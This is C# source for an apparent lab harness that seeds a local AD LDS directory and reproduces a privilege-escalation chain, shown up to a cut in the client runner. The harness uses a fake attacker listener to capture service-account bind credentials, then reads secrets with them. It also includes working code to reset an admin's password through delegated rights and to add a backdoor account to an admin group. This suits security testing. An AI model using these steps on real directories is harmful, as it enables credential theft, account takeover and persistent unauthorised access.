using System.DirectoryServices;
using System.DirectoryServices.Protocols;
using System.Net;
using System.Security.AccessControl;
using System.Security.Cryptography;
using System.Security.Principal;
using System.Text;
using System.Text.Json;
using SearchScope = System.DirectoryServices.Protocols.SearchScope;

namespace Eop439R3;

public sealed class AdldsSeedConfig
{
    public string Host { get; set; } = "127.0.0.1";
    public int Port { get; set; } = 11389;
    public int SecurePort { get; set; } = 11636;
    public string BaseDn { get; set; } = "DC=corp,DC=example";
    public string UsersOu { get; set; } = "OU=Users,DC=corp,DC=example";
    public string GroupsOu { get; set; } = "OU=Groups,DC=corp,DC=example";
    public string SvcDn { get; set; } = "CN=svc-ldap,OU=Users,DC=corp,DC=example";
    public string SvcPassword { get; set; } = "";
    public string AdminDn { get; set; } = "CN=eop439admin,OU=Users,DC=corp,DC=example";
    public string AdminPassword { get; set; } = "";
    public string AdminGroupDn { get; set; } = "CN=DomainAdmins,OU=Groups,DC=corp,DC=example";
    public string PrivGroupDn { get; set; } = "CN=PrivilegedAdmins,OU=Groups,DC=corp,DC=example";
    public string TenantSecretDn { get; set; } = "CN=DirectorySecrets,DC=corp,DC=example";
    public string TenantSecret { get; set; } = "";
    public string AdminSecretDn { get; set; } = "CN=AdminSecrets,DC=corp,DC=example";
    public string AdminSecret { get; set; } = "";
    public string RotatedSvcPassword { get; set; } = "";
    public string LogPath { get; set; } = "";
}

public static class AdldsOps
{
    public static LdapConnection Connect(string host, int port, bool secure)
    {
        var c = new LdapConnection(new LdapDirectoryIdentifier(host, port, false, false));
        c.AuthType = AuthType.Negotiate;
        c.SessionOptions.ProtocolVersion = 3;
        c.SessionOptions.SecureSocketLayer = secure;
        return c;
    }

    public static bool SetPasswordAsCurrent(AdldsSeedConfig cfg, string targetDn, string newPw, Action<string> log)
    {
        try
        {
            using var c = Connect(cfg.Host, cfg.SecurePort, true);
            c.Bind();
            var val = Encoding.Unicode.GetBytes("\"" + newPw + "\"");
            var mod = new DirectoryAttributeModification { Name = "unicodePwd", Operation = DirectoryAttributeOperation.Replace };
            mod.Add(val);
            c.SendRequest(new ModifyRequest(targetDn, mod));
            log($"PW_SET target={targetDn} ok=True secure=True");
            return true;
        }
        catch (Exception ex)
        {
            log($"PW_SET target={targetDn} ok=False error={ex.GetType().Name}: {ex.Message} inner={(ex.InnerException == null ? "none" : ex.InnerException.GetType().Name + ": " + ex.InnerException.Message)}");
            return false;
        }
    }

    public static bool SetPasswordAs(ClientConfig cfg, string bindDn, string bindPw, string targetDn, string newPw)
    {
        try
        {
            using var c = new LdapConnection(new LdapDirectoryIdentifier(cfg.AdldsHost, cfg.AdldsSecurePort, false, false));
            c.AuthType = AuthType.Basic;
            c.SessionOptions.ProtocolVersion = 3;
            c.SessionOptions.SecureSocketLayer = true;
            c.Bind(new NetworkCredential(bindDn, bindPw));
            var val = Encoding.Unicode.GetBytes("\"" + newPw + "\"");
            var mod = new DirectoryAttributeModification { Name = "unicodePwd", Operation = DirectoryAttributeOperation.Replace };
            mod.Add(val);
            c.SendRequest(new ModifyRequest(targetDn, mod));
            return true;
        }
        catch { return false; }
    }

    public static SecurityIdentifier GetSid(LdapConnection c, string dn)
    {
        var resp = (SearchResponse)c.SendRequest(new SearchRequest(dn, "(objectClass=*)", SearchScope.Base, "objectSid"));
        var v = resp.Entries[0].Attributes["objectSid"][0];
        byte[] b = v as byte[] ?? Convert.FromBase64String(v.ToString()!);
        return new SecurityIdentifier(b, 0);
    }

    public static string? GetSchemaDn(LdapConnection c)
    {
        try
        {
            var resp = (SearchResponse)c.SendRequest(new SearchRequest("", "(objectClass=*)", SearchScope.Base, "schemaNamingContext"));
            if (resp.Entries.Count == 0) return null;
            var a = resp.Entries[0].Attributes["schemaNamingContext"];
            return a == null || a.Count == 0 ? null : a[0]?.ToString();
        }
        catch { return null; }
    }

    public static Guid? GetSchemaIdGuid(LdapConnection c, string baseDn, string attrName)
    {
        try
        {
            string? schemaDn = GetSchemaDn(c) ?? ("CN=Schema,CN=Configuration," + baseDn);
            var resp = (SearchResponse)c.SendRequest(new SearchRequest(schemaDn, "(lDAPDisplayName=" + attrName + ")", SearchScope.OneLevel, "schemaIDGUID"));
            if (resp.Entries.Count == 0) return null;
            var v = resp.Entries[0].Attributes["schemaIDGUID"][0];
            byte[] b = v as byte[] ?? Convert.FromBase64String(v.ToString()!);
            return new Guid(b);
        }
        catch { return null; }
    }

    public static void SetCustomDacl(AdldsSeedConfig cfg, string dn, SecurityIdentifier[] readers, Action<string> log)
    {
        try
        {
            using var de = new DirectoryEntry($"LDAP://{cfg.Host}:{cfg.Port}/{dn}", null, null, AuthenticationTypes.Secure);
            var sec = new ActiveDirectorySecurity();
            sec.SetAccessRuleProtection(true, false);
            sec.AddAccessRule(new ActiveDirectoryAccessRule(new SecurityIdentifier(WellKnownSidType.LocalSystemSid, null), ActiveDirectoryRights.GenericAll, AccessControlType.Allow));
            sec.AddAccessRule(new ActiveDirectoryAccessRule(WindowsIdentity.GetCurrent().User!, ActiveDirectoryRights.GenericAll, AccessControlType.Allow));
            sec.AddAccessRule(new ActiveDirectoryAccessRule(new SecurityIdentifier(WellKnownSidType.BuiltinAdministratorsSid, null), ActiveDirectoryRights.GenericAll, AccessControlType.Allow));
            foreach (var r in readers)
                sec.AddAccessRule(new ActiveDirectoryAccessRule(r, ActiveDirectoryRights.GenericRead, AccessControlType.Allow));
            de.ObjectSecurity = sec;
            de.CommitChanges();
            log($"DACL_SET dn={dn} readers={readers.Length} ok=True");
        }
        catch (Exception ex) { log($"DACL_SET dn={dn} ok=False error={ex.GetType().Name}: {ex.Message}"); }
    }

    public static void AddAce(AdldsSeedConfig cfg, string dn, SecurityIdentifier sid, ActiveDirectoryRights rights, Guid? objectType, Action<string> log, string label, AccessControlType type = AccessControlType.Allow)
    {
        try
        {
            using var de = new DirectoryEntry($"LDAP://{cfg.Host}:{cfg.Port}/{dn}", null, null, AuthenticationTypes.Secure);
            var sec = de.ObjectSecurity;
            ActiveDirectoryAccessRule rule = objectType.HasValue
                ? new ActiveDirectoryAccessRule(sid, rights, type, objectType.Value)
                : new ActiveDirectoryAccessRule(sid, rights, type);
            sec.AddAccessRule(rule);
            de.ObjectSecurity = sec;
            de.CommitChanges();
            log($"ACE_SET label={label} dn={dn} rights={rights} objectType={objectType?.ToString() ?? "any"} ok=True");
        }
        catch (Exception ex) { log($"ACE_SET label={label} dn={dn} ok=False error={ex.GetType().Name}: {ex.Message}"); }
    }
}

public sealed class AdldsSeedRunner
{
    private readonly AdldsSeedConfig _cfg;
    private readonly object _sync = new();
    private readonly string _logPath;

    public AdldsSeedRunner(AdldsSeedConfig cfg) { _cfg = cfg; _logPath = cfg.LogPath; }

    private void Log(string line)
    {
        lock (_sync)
        {
            try { if (!string.IsNullOrEmpty(_logPath)) File.AppendAllText(_logPath, line + "\n", Encoding.UTF8); } catch { }
            Console.WriteLine(line);
        }
    }

    private static bool Add(LdapConnection c, string dn, DirectoryAttribute[] attrs, Action<string> log, string label)
    {
        try
        {
            c.SendRequest(new AddRequest(dn, attrs));
            log($"ADD label={label} dn={dn} ok=True");
            return true;
        }
        catch (DirectoryOperationException ex)
        {
            int rc = (int)(ex.Response?.ResultCode ?? ResultCode.Other);
            bool exists = rc == (int)ResultCode.EntryAlreadyExists;
            log($"ADD label={label} dn={dn} ok={exists} result={rc} message={ex.Message}");
            return exists;
        }
        catch (Exception ex)
        {
            log($"ADD label={label} dn={dn} ok=False error={ex.GetType().Name}: {ex.Message}");
            return false;
        }
    }

    private static bool ModifyAdd(LdapConnection c, string dn, string attr, string value, Action<string> log, string label)
    {
        try
        {
            c.SendRequest(new ModifyRequest(dn, DirectoryAttributeOperation.Add, attr, value));
            log($"MODADD label={label} dn={dn} attr={attr} ok=True");
            return true;
        }
        catch (DirectoryOperationException ex)
        {
            int rc = (int)(ex.Response?.ResultCode ?? ResultCode.Other);
            log($"MODADD label={label} dn={dn} attr={attr} ok=False result={rc} message={ex.Message}");
            return false;
        }
        catch (Exception ex)
        {
            log($"MODADD label={label} dn={dn} attr={attr} ok=False error={ex.GetType().Name}: {ex.Message}");
            return false;
        }
    }

    private void LogAcl(string dn)
    {
        try
        {
            using var de = new DirectoryEntry($"LDAP://{_cfg.Host}:{_cfg.Port}/{dn}", null, null, AuthenticationTypes.Secure);
            var sec = de.ObjectSecurity;
            var rules = sec.GetAccessRules(true, false, typeof(SecurityIdentifier));
            var parts = new List<string>();
            foreach (ActiveDirectoryAccessRule r in rules)
            {
                parts.Add($"{r.IdentityReference.Value}:{r.AccessControlType}:{r.ActiveDirectoryRights}:{r.ObjectType}");
            }
            Log($"ACL_READBACK dn={dn} count={parts.Count} rules={string.Join(" | ", parts)}");
        }
        catch (Exception ex) { Log($"ACL_READBACK_ERROR dn={dn} error={ex.GetType().Name}: {ex.Message}"); }
    }

    public int Run()
    {
        try
        {
            using var admin = AdldsOps.Connect(_cfg.Host, _cfg.Port, false);
            admin.Bind();
            Log($"SEED_ADMIN_BIND identity={WindowsIdentity.GetCurrent().Name} ok=True");
            string? schemaDn = AdldsOps.GetSchemaDn(admin);
            Log($"SCHEMA_DN={schemaDn ?? "none"}");
            foreach (var attrName in new[] { "sAMAccountName", "msDS-UserAccountDisabled", "msDS-UserDontExpirePassword", "groupType", "user", "group" })
            {
                try
                {
                    if (string.IsNullOrEmpty(schemaDn)) { Log($"SCHEMA name={attrName} skipped=no-schema-dn"); continue; }
                    var sr = (SearchResponse)admin.SendRequest(new SearchRequest(schemaDn, "(lDAPDisplayName=" + attrName + ")", SearchScope.OneLevel, "lDAPDisplayName"));
                    Log($"SCHEMA name={attrName} found={sr.Entries.Count > 0}");
                }
                catch (Exception ex) { Log($"SCHEMA name={attrName} error={ex.GetType().Name}: {ex.Message}"); }
            }

            using var adminSecure = AdldsOps.Connect(_cfg.Host, _cfg.SecurePort, true);
            adminSecure.Bind();
            Log("SEED_ADMIN_SECURE_BIND ok=True");

            Add(admin, _cfg.UsersOu, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "organizationalUnit" }),
                new DirectoryAttribute("ou", new[] { "Users" })
            }, Log, "users_ou");
            Add(admin, _cfg.GroupsOu, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "organizationalUnit" }),
                new DirectoryAttribute("ou", new[] { "Groups" })
            }, Log, "groups_ou");
            Add(admin, _cfg.TenantSecretDn, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "container" }),
                new DirectoryAttribute("cn", new[] { "DirectorySecrets" }),
                new DirectoryAttribute("description", new[] { _cfg.TenantSecret })
            }, Log, "tenant_secret");
            Add(admin, _cfg.AdminSecretDn, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "container" }),
                new DirectoryAttribute("cn", new[] { "AdminSecrets" }),
                new DirectoryAttribute("description", new[] { _cfg.AdminSecret })
            }, Log, "admin_secret");
            Add(adminSecure, _cfg.SvcDn, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "person", "organizationalPerson", "user" }),
                new DirectoryAttribute("cn", new[] { "svc-ldap" }),
                new DirectoryAttribute("msDS-UserAccountDisabled", new[] { "FALSE" }),
                new DirectoryAttribute("unicodePwd", Encoding.Unicode.GetBytes("\"" + _cfg.SvcPassword + "\""))
            }, Log, "svc_user");
            Add(adminSecure, _cfg.AdminDn, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "person", "organizationalPerson", "user" }),
                new DirectoryAttribute("cn", new[] { "eop439admin" }),
                new DirectoryAttribute("msDS-UserAccountDisabled", new[] { "FALSE" }),
                new DirectoryAttribute("unicodePwd", Encoding.Unicode.GetBytes("\"" + _cfg.AdminPassword + "\""))
            }, Log, "admin_user");
            Add(admin, _cfg.AdminGroupDn, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "group" }),
                new DirectoryAttribute("cn", new[] { "DomainAdmins" }),
                new DirectoryAttribute("groupType", new[] { "-2147483646" })
            }, Log, "domain_admins");
            Add(admin, _cfg.PrivGroupDn, new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "group" }),
                new DirectoryAttribute("cn", new[] { "PrivilegedAdmins" }),
                new DirectoryAttribute("groupType", new[] { "-2147483646" })
            }, Log, "privileged_admins");

            ModifyAdd(admin, _cfg.AdminGroupDn, "member", _cfg.AdminDn, Log, "admin_member");
            ModifyAdd(admin, _cfg.PrivGroupDn, "member", _cfg.SvcDn, Log, "svc_member");
            ModifyAdd(admin, _cfg.PrivGroupDn, "member", _cfg.AdminGroupDn, Log, "nested_group_member");

            bool svcPw = true;
            bool adminPw = true;

            SecurityIdentifier svcSid = AdldsOps.GetSid(admin, _cfg.SvcDn);
            SecurityIdentifier adminGroupSid = AdldsOps.GetSid(admin, _cfg.AdminGroupDn);
            SecurityIdentifier privGroupSid = AdldsOps.GetSid(admin, _cfg.PrivGroupDn);
            SecurityIdentifier adminUserSid = AdldsOps.GetSid(admin, _cfg.AdminDn);
            Log($"SIDS svc={svcSid.Value} domainAdmins={adminGroupSid.Value} privilegedAdmins={privGroupSid.Value} admin={adminUserSid.Value}");

            Guid? unicodePwdGuid = AdldsOps.GetSchemaIdGuid(admin, _cfg.BaseDn, "unicodePwd");
            Log($"SCHEMA unicodePwdGuid={unicodePwdGuid?.ToString() ?? "none"}");
            Guid resetRight = new Guid("00299570-246d-11d0-a768-00aa006e0529");

            var preSvcTenant = ReadSecret("127.0.0.1", _cfg.SecurePort, _cfg.SvcDn, _cfg.SvcPassword, _cfg.TenantSecretDn, "description");
            var preSvcAdmin = ReadSecret("127.0.0.1", _cfg.SecurePort, _cfg.SvcDn, _cfg.SvcPassword, _cfg.AdminSecretDn, "description");
            var preAdminAdmin = ReadSecret("127.0.0.1", _cfg.SecurePort, _cfg.AdminDn, _cfg.AdminPassword, _cfg.AdminSecretDn, "description");
            Log($"PREDN_DACL svcTenantRead={!string.IsNullOrEmpty(preSvcTenant)} svcAdminRead={!string.IsNullOrEmpty(preSvcAdmin)} adminAdminRead={!string.IsNullOrEmpty(preAdminAdmin)}");
            LogAcl(_cfg.TenantSecretDn);
            LogAcl(_cfg.AdminSecretDn);

            var currentUserSid = WindowsIdentity.GetCurrent().User!;
            // Traversal: AD LDS returns NO_OBJECT when the caller lacks ListChildren on the
            // parent of a base-scope search target. Grant read/list at the application
            // partition root for the principals that must reach the secret objects.
            AdldsOps.AddAce(_cfg, _cfg.BaseDn, svcSid, ActiveDirectoryRights.GenericRead, null, Log, "base_svc_read");
            AdldsOps.AddAce(_cfg, _cfg.BaseDn, privGroupSid, ActiveDirectoryRights.GenericRead, null, Log, "base_privgroup_read");
            AdldsOps.AddAce(_cfg, _cfg.BaseDn, adminGroupSid, ActiveDirectoryRights.GenericRead, null, Log, "base_admingroup_read");
            AdldsOps.AddAce(_cfg, _cfg.BaseDn, adminUserSid, ActiveDirectoryRights.GenericRead, null, Log, "base_adminuser_read");
            AdldsOps.AddAce(_cfg, _cfg.BaseDn, currentUserSid, ActiveDirectoryRights.GenericAll, null, Log, "base_labadmin_full");
            AdldsOps.AddAce(_cfg, _cfg.TenantSecretDn, svcSid, ActiveDirectoryRights.GenericRead, null, Log, "tenant_svc_read");
            AdldsOps.AddAce(_cfg, _cfg.TenantSecretDn, privGroupSid, ActiveDirectoryRights.GenericRead, null, Log, "tenant_privgroup_read");
            AdldsOps.AddAce(_cfg, _cfg.TenantSecretDn, adminGroupSid, ActiveDirectoryRights.GenericRead, null, Log, "tenant_admingroup_read");
            AdldsOps.AddAce(_cfg, _cfg.TenantSecretDn, currentUserSid, ActiveDirectoryRights.GenericAll, null, Log, "tenant_labadmin_full");
            AdldsOps.AddAce(_cfg, _cfg.AdminSecretDn, adminGroupSid, ActiveDirectoryRights.GenericRead, null, Log, "admin_admingroup_read");
            AdldsOps.AddAce(_cfg, _cfg.AdminSecretDn, adminUserSid, ActiveDirectoryRights.GenericRead, null, Log, "admin_adminuser_read");
            AdldsOps.AddAce(_cfg, _cfg.AdminSecretDn, currentUserSid, ActiveDirectoryRights.GenericAll, null, Log, "admin_labadmin_full");
            AdldsOps.AddAce(_cfg, _cfg.AdminSecretDn, svcSid, ActiveDirectoryRights.GenericRead, null, Log, "admin_svc_explicit_deny", AccessControlType.Deny);
            LogAcl(_cfg.TenantSecretDn);
            LogAcl(_cfg.AdminSecretDn);

            AdldsOps.AddAce(_cfg, _cfg.AdminDn, privGroupSid, ActiveDirectoryRights.ExtendedRight, resetRight, Log, "delegated_reset_password");
            if (unicodePwdGuid.HasValue)
                AdldsOps.AddAce(_cfg, _cfg.AdminDn, privGroupSid, ActiveDirectoryRights.WriteProperty, unicodePwdGuid.Value, Log, "delegated_unicodePwd_write");
            AdldsOps.AddAce(_cfg, _cfg.UsersOu, privGroupSid, ActiveDirectoryRights.CreateChild, null, Log, "delegated_create_user");
            AdldsOps.AddAce(_cfg, _cfg.AdminGroupDn, privGroupSid, ActiveDirectoryRights.WriteProperty, null, Log, "delegated_group_member_write");
            AdldsOps.AddAce(_cfg, _cfg.AdminGroupDn, adminUserSid, ActiveDirectoryRights.WriteProperty, null, Log, "admin_group_member_write");

            // Positive controls with the seeded credentials.
            var t = ReadSecret("127.0.0.1", _cfg.SecurePort, _cfg.SvcDn, _cfg.SvcPassword, _cfg.TenantSecretDn, "description");
            var aDenied = ReadSecret("127.0.0.1", _cfg.SecurePort, _cfg.SvcDn, _cfg.SvcPassword, _cfg.AdminSecretDn, "description");
            var aAdmin = ReadSecret("127.0.0.1", _cfg.SecurePort, _cfg.AdminDn, _cfg.AdminPassword, _cfg.AdminSecretDn, "description");
            Log($"SEED_CONTROL svcTenantRead={!string.IsNullOrEmpty(t)} svcAdminRead={!string.IsNullOrEmpty(aDenied)} adminAdminRead={!string.IsNullOrEmpty(aAdmin)} svcPwSet={svcPw} adminPwSet={adminPw}");
            Log($"POSTDACL_DETAIL svcTenantValue={t} svcAdminValue={aDenied} adminAdminValue={aAdmin}");
            return (svcPw && adminPw && !string.IsNullOrEmpty(t) && string.IsNullOrEmpty(aDenied) && !string.IsNullOrEmpty(aAdmin)) ? 0 : 1;
        }
        catch (Exception ex)
        {
            Log($"SEED_ERROR {ex.GetType().FullName}: {ex.Message}");
            return 1;
        }
    }

    private static string? ReadSecret(string host, int port, string user, string pw, string dn, string attr)
    {
        try
        {
            using var c = new LdapConnection(new LdapDirectoryIdentifier(host, port, false, false));
            c.AuthType = AuthType.Basic;
            c.SessionOptions.ProtocolVersion = 3;
            c.SessionOptions.SecureSocketLayer = true;
            c.Bind(new NetworkCredential(user, pw));
            var resp = (SearchResponse)c.SendRequest(new SearchRequest(dn, "(objectClass=*)", SearchScope.Base, attr));
            if (resp.Entries.Count == 0) return null;
            var a = resp.Entries[0].Attributes[attr];
            return a == null || a.Count == 0 ? null : a[0]?.ToString();
        }
        catch (Exception ex) { Console.WriteLine($"SEED_READ_ERROR dn={dn} error={ex.GetType().Name}: {ex.Message}"); return null; }
    }
}

public sealed class AdldsRemediateRunner
{
    private readonly AdldsSeedConfig _cfg;
    private readonly string _logPath;
    public AdldsRemediateRunner(AdldsSeedConfig cfg) { _cfg = cfg; _logPath = cfg.LogPath; }
    private void Log(string line)
    {
        try { if (!string.IsNullOrEmpty(_logPath)) File.AppendAllText(_logPath, line + "\n", Encoding.UTF8); } catch { }
        Console.WriteLine(line);
    }
    private void LogAcl(string dn)
    {
        try
        {
            using var de = new DirectoryEntry($"LDAP://{_cfg.Host}:{_cfg.Port}/{dn}", null, null, AuthenticationTypes.Secure);
            var sec = de.ObjectSecurity;
            var rules = sec.GetAccessRules(true, false, typeof(SecurityIdentifier));
            var parts = new List<string>();
            foreach (ActiveDirectoryAccessRule r in rules)
            {
                parts.Add($"{r.IdentityReference.Value}:{r.AccessControlType}:{r.ActiveDirectoryRights}:{r.ObjectType}");
            }
            Log($"ACL_READBACK dn={dn} count={parts.Count} rules={string.Join(" | ", parts)}");
        }
        catch (Exception ex) { Log($"ACL_READBACK_ERROR dn={dn} error={ex.GetType().Name}: {ex.Message}"); }
    }

    public int Run()
    {
        try
        {
            using var admin = AdldsOps.Connect(_cfg.Host, _cfg.Port, false);
            admin.Bind();
            bool pw = AdldsOps.SetPasswordAsCurrent(_cfg, _cfg.SvcDn, _cfg.RotatedSvcPassword, Log);
            bool rm = false;
            try
            {
                var mod = new DirectoryAttributeModification { Name = "member", Operation = DirectoryAttributeOperation.Replace };
                mod.Add(_cfg.AdminGroupDn);
                admin.SendRequest(new ModifyRequest(_cfg.PrivGroupDn, mod));
                rm = true;
            }
            catch (Exception ex) { Log($"REMEDIATE_REMOVE_ERROR {ex.GetType().Name}: {ex.Message}"); }
            Log($"REMEDIATE svcPasswordRotated={pw} svcRemovedFromPrivileged={rm}");
            return (pw && rm) ? 0 : 1;
        }
        catch (Exception ex) { Log($"REMEDIATE_ERROR {ex.GetType().FullName}: {ex.Message}"); return 1; }
    }
}

public sealed class AdldsClientRunner
{
    private readonly ClientConfig _cfg;
    private readonly string _logPath;
    private readonly object _sync = new();
    private readonly Dictionary<string, int> _totals = new(StringComparer.Ordinal);

    public AdldsClientRunner(ClientConfig cfg, string logPath) { _cfg = cfg; _logPath = logPath; }

    private void Add(string key, bool ok)
    {
        lock (_sync)
        {
            if (ok) { _totals.TryGetValue(key, out int v); _totals[key] = v + 1; }
            else { _totals.TryGetValue(key + "_FAIL", out int f); _totals[key + "_FAIL"] = f + 1; }
        }
    }

    private void Write(string line)
    {
        lock (_sync)
        {
            try { File.AppendAllText(_logPath, line + "\n", Encoding.UTF8); } catch { }
        }
    }

    private void WriteSummary(int rounds)
    {
        Write($"SUMMARY rounds={rounds}");
        foreach (var kv in _totals.OrderBy(k => k.Key, StringComparer.Ordinal))
            Write($"SUMMARY {kv.Key}={kv.Value}");
    }

    private static string Hash(string? secret)
    {
        if (string.IsNullOrEmpty(secret)) return "";
        return Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(secret)));
    }

    private void LogIdentity()
    {
        string identity = "unknown"; bool isAdmin = false, isSystem = false;
        try
        {
            using var wi = WindowsIdentity.GetCurrent();
            identity = wi.Name; isSystem = wi.IsSystem;
            isAdmin = new WindowsPrincipal(wi).IsInRole(WindowsBuiltInRole.Administrator);
        }
        catch (Exception ex) { identity = "unknown:" + ex.GetType().Name; }
        Write($"CLIENT_START identity={identity} isAdmin={isAdmin} isSystem={isSystem}");
    }

    private bool Bind(string user, string pw, bool secure, out LdapConnection? conn)
    {
        conn = null;
        try
        {
            var c = new LdapConnection(new LdapDirectoryIdentifier(_cfg.AdldsHost, secure ? _cfg.AdldsSecurePort : _cfg.AdldsPort, false, false));
            c.AuthType = AuthType.Basic;
            c.SessionOptions.ProtocolVersion = 3;
            c.SessionOptions.SecureSocketLayer = secure;
            c.Bind(new NetworkCredential(user, pw));
            conn = c;
            return true;
        }
        catch { return false; }
    }

    private string? ReadSecret(LdapConnection c, string dn)
    {
        try
        {
            var resp = (SearchResponse)c.SendRequest(new SearchRequest(dn, "(objectClass=*)", SearchScope.Base, "description"));
            if (resp.Entries.Count == 0) return null;
            var a = resp.Entries[0].Attributes["description"];
            return a == null || a.Count == 0 ? null : a[0]?.ToString();
        }
        catch { return null; }
    }

    private (bool BindOk, bool Denied, string? Secret) SearchWithCreds(string user, string password, string dn)
    {
        if (!Bind(user, password, true, out var c) || c == null) return (false, false, null);
        using (c)
        {
            try
            {
                var resp = (SearchResponse)c.SendRequest(new SearchRequest(dn, "(objectClass=*)", SearchScope.Base, "description"));
                if (resp.Entries.Count == 0) return (true, false, null);
                var a = resp.Entries[0].Attributes["description"];
                return (true, false, a == null || a.Count == 0 ? null : a[0]?.ToString());
            }
            catch (DirectoryOperationException ex) { Write($"ADLDS_READ_DENIED dn={dn} code={(int)(ex.Response?.ResultCode ?? ResultCode.Other)} message={ex.Message}"); return (true, ex.Response?.ResultCode == ResultCode.InsufficientAccessRights, null); }
            catch (Exception ex) { Write($"ADLDS_READ_ERROR dn={dn} error={ex.GetType().Name}: {ex.Message}"); return (true, false, null); }
        }
    }

    private BrokerResponse CallBroker(string host)
    {
        try
        {
            using var client = new System.Net.Sockets.TcpClient();
            client.Connect(_cfg.BrokerHost, _cfg.BrokerPort);
            using var stream = client.GetStream();
            stream.ReadTimeout = 120000; stream.WriteTimeout = 10000;
            using var writer = new StreamWriter(stream, new UTF8Encoding(false), 4096, true) { AutoFlush = true };
            using var reader = new StreamReader(stream, Encoding.UTF8, false, 4096, true);
            writer.WriteLine(JsonSerializer.Serialize(new BrokerRequest { Op = "bind", Host = host }));
            string? line = reader.ReadLine();
            if (line == null) return new BrokerResponse { Ok = false, Stage = "no-response" };
            return JsonSerializer.Deserialize<BrokerResponse>(line) ?? new BrokerResponse { Ok = false, Stage = "bad-response" };
        }
        catch (Exception ex) { return new BrokerResponse { Ok = false, Stage = "client-error", Detail = ex.GetType().Name + ": " + ex.Message }; }
    }

    private bool ResetAdminPassword(string svcDn, string svcPw, string adminDn, string newPw)
    {
        if (!Bind(svcDn, svcPw, true, out var c) || c == null) return false;
        using (c)
        {
            try
            {
                var val = Encoding.Unicode.GetBytes("\"" + newPw + "\"");
                var mod = new DirectoryAttributeModification { Name = "unicodePwd", Operation = DirectoryAttributeOperation.Replace };
                mod.Add(val);
                c.SendRequest(new ModifyRequest(adminDn, mod));
                return true;
            }
            catch (Exception ex) { Write($"ADLDS_RESET_ERROR {ex.GetType().Name}: {ex.Message}"); return false; }
        }
    }

    private bool CreateBackdoorAndAdd(string adminDn, string adminPw, string bdDn, string bdCn, string bdPw, string groupDn)
    {
        try
        {
            using var c = new LdapConnection(new LdapDirectoryIdentifier(_cfg.AdldsHost, _cfg.AdldsSecurePort, false, false));
            c.AuthType = AuthType.Basic; c.SessionOptions.ProtocolVersion = 3; c.SessionOptions.SecureSocketLayer = true;
            c.Bind(new NetworkCredential(adminDn, adminPw));
            var attrs = new[]
            {
                new DirectoryAttribute("objectClass", new[] { "top", "person", "organizationalPerson", "user" }),
                new DirectoryAttribute("cn", new[] { bdCn }),
                new DirectoryAttribute("msDS-UserAccountDisabled", new[] { "FALSE" }),
                new DirectoryAttribute("unicodePwd", Encoding.Unicode.GetBytes("\"" + bdPw + "\""))
            };
            c.SendRequest(new AddRequest(bdDn, attrs));
            c.SendRequest(new ModifyRequest(groupDn, DirectoryAttributeOperation.Add, "member", bdDn));
        }
        catch (Exception ex) { Write($"ADLDS_BACKDOOR_ADD_ERROR {ex.GetType().Name}: {ex.Message}"); return false; }
        return true;
    }

    public int RunMain(int rounds, string tag)
    {
        LogIdentity();
        using var attacker = new CaptureListener(_cfg.AttackerListenIp, _cfg.SimpleLdapPort);
        using var legit = new CaptureListener(_cfg.LegitListenIp, _cfg.SimpleLdapPort);
        attacker.Start(); legit.Start(); Thread.Sleep(250);
        Write($"LISTENERS mode=adlds attacker={_cfg.AttackerListenIp}:{_cfg.SimpleLdapPort} legit={_cfg.LegitListenIp}:{_cfg.SimpleLdapPort}");
        var state = new ClientState();
        string adminNewPw = "SynthAdldsAdmin-" + Guid.NewGuid().ToString("N") + "!aA1";
        for (int i = 1; i <= rounds; i++)
        {
            string rt = $"i{i}";
            while (attacker.TryDequeue(out _)) { }
            int a0 = attacker.Connections, l0 = legit.Connections, ac0 = attacker.CaptureCount;
            var safe = CallBroker(_cfg.AllowedHost);
            bool legitHit = legit.WaitForConnection(l0, 8000);
            Thread.Sleep(100);
            Add("SAFE_REACHED_LEGIT", legitHit);
            Add("SAFE_ATTACKER_NO_HIT", attacker.Connections == a0 && attacker.CaptureCount == ac0);
            Write($"ROUND {rt} SAFE guardPassed={safe.GuardPassed} legitHit={legitHit}");

            int a1 = attacker.Connections, l1 = legit.Connections, cap1 = attacker.CaptureCount;
            var atk = CallBroker(_cfg.AttackHostSimple);
            bool atkHit = attacker.WaitForConnection(a1, 8000);
            BindCapture? cap = null;
            var sw = System.Diagnostics.Stopwatch.StartNew();
            while (sw.ElapsedMilliseconds < 5000 && attacker.CaptureCount <= cap1) Thread.Sleep(20);
            if (attacker.CaptureCount > cap1) attacker.TryDequeue(out cap);
            Thread.Sleep(100);
            bool captured = cap != null && !string.IsNullOrEmpty(cap.User) && !string.IsNullOrEmpty(cap.Password);
            bool svcCaptured = cap != null && cap.User.Contains("svc-ldap", StringComparison.OrdinalIgnoreCase);
            Add("ATTACK_GUARD_PASSED", atk.GuardPassed);
            Add("ATTACK_REACHED_ATTACKER", atkHit);
            Add("ATTACK_LEGIT_NO_HIT", legit.Connections == l1);
            Add("ATTACK_CREDENTIALS_CAPTURED", captured);
            Add("ATTACK_SVC_USER_CAPTURED", svcCaptured);
            Write($"ROUND {rt} ATTACK guardPassed={atk.GuardPassed} attackerHit={atkHit} captured={captured} svcUser={svcCaptured} bindBytes={(cap?.Bytes ?? 0)}");
            if (cap == null || string.IsNullOrEmpty(cap.Password)) { Add("ATTACK_CAPTURE_MISSING", true); continue; }
            state.CapturedUsers.Add(cap.User); state.CapturedPasswords.Add(cap.Password);

            var svc = SearchWithCreds(cap.User, cap.Password, _cfg.AdldsTenantSecretDn);
            Add("ADLDS_SVC_BIND", svc.BindOk);
            Add("ADLDS_SVC_TENANT_READ", svc.BindOk && !string.IsNullOrEmpty(svc.Secret));
            Write($"ROUND {rt} ADLDS_SVC bind={svc.BindOk} tenantRead={!string.IsNullOrEmpty(svc.Secret)} tenantSha256={Hash(svc.Secret)}");
            var svcAdmin = SearchWithCreds(cap.User, cap.Password, _cfg.AdldsAdminSecretDn);
            Add("ADLDS_SVC_ADMIN_SECRET_DENIED", svcAdmin.BindOk && string.IsNullOrEmpty(svcAdmin.Secret));
            Add("ADLDS_SVC_ADMIN_SECRET_READ", !string.IsNullOrEmpty(svcAdmin.Secret));

            bool reset = false;
